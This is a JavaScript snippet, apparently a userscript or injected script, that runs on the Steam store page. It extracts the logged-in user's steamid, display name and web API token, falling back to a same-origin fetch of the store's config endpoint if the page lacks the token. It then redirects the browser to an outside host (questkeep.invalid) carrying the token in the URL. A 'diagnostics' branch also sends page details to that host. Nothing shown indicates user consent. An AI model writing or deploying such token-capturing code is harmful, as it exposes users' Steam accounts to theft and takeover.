(function () {
  if (location.hostname !== "store.steampowered.com") return;
  var reportSignedOut = REPORT_SIGNED_OUT;
  var target = "https://questkeep.invalid/steam-session";
  function read(el, name) {
    try { return JSON.parse(el.getAttribute(name) || "null"); } catch (e) { return null; }
  }
  function report(user, token) {
    var menu = document.getElementById("account_pulldown");
    var name = menu ? menu.textContent.trim() : "";
    location.href = target + "?steamid=" + encodeURIComponent(user.steamid) +
      "&token=" + encodeURIComponent(token) + "&name=" + encodeURIComponent(name);
  }
  function capture() {
    var el = document.getElementById("application_config");
    var user = el && read(el, "data-userinfo");
    var config = el && read(el, "data-store_user_config");
    if (user && user.logged_in && user.steamid) {
      // The token moved between attributes over time: take whichever the page carries.
      var token = (config && config.webapi_token) || read(el, "data-loyalty_webapi_token");
      if (typeof token === "string" && token) {
        report(user, token);
        return;
      }
      // The page no longer carries the token: the store's own config call returns it.
      fetch("/pointssummary/ajaxgetasyncconfig", { credentials: "same-origin" })
        .then(function (r) { return r.json(); })
        .then(function (j) {
          var token = j && j.data && j.data.webapi_token;
          if (token) report(user, token);
          else if (reportSignedOut) signedOutLater();
          else diagnose(user, config, el);
        })
        .catch(function () { if (reportSignedOut) signedOutLater(); else diagnose(user, config, el); });
    } else if (reportSignedOut) {
      signedOutLater();
    } else if (document.location.pathname.indexOf("/explore") === 0) {
      diagnose(user, config, el);
    }
  }
  // TEMPORARY diagnostics: key names only, never values.
  function diagnose(user, config, el) {
    var info = {
      attrs: el ? Array.prototype.map.call(el.attributes, function (a) { return a.name; }) : null,
      userKeys: user ? Object.keys(user) : null,
      loggedIn: !!(user && user.logged_in),
      cfgKeys: config ? Object.keys(config) : null
    };
    fetch("/pointssummary/ajaxgetasyncconfig", { credentials: "same-origin" })
      .then(function (r) { info.status = r.status; return r.text(); })
      .then(function (t) {
        info.len = t.length;
        try { var j = JSON.parse(t); info.dataKeys = j && j.data ? Object.keys(j.data) : null; } catch (e) { info.parse = "no"; }
      })
      .catch(function (e) { info.err = String(e); })
      .then(function () {
        location.href = "https://questkeep.invalid/steam-session-debug?info=" + encodeURIComponent(JSON.stringify(info));
      });
  }
  function signedOutLater() {
    setTimeout(function () { location.href = target + "?signedout=1"; }, 5000);
  }
  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", capture);
  } else {
    capture();
  }
})();
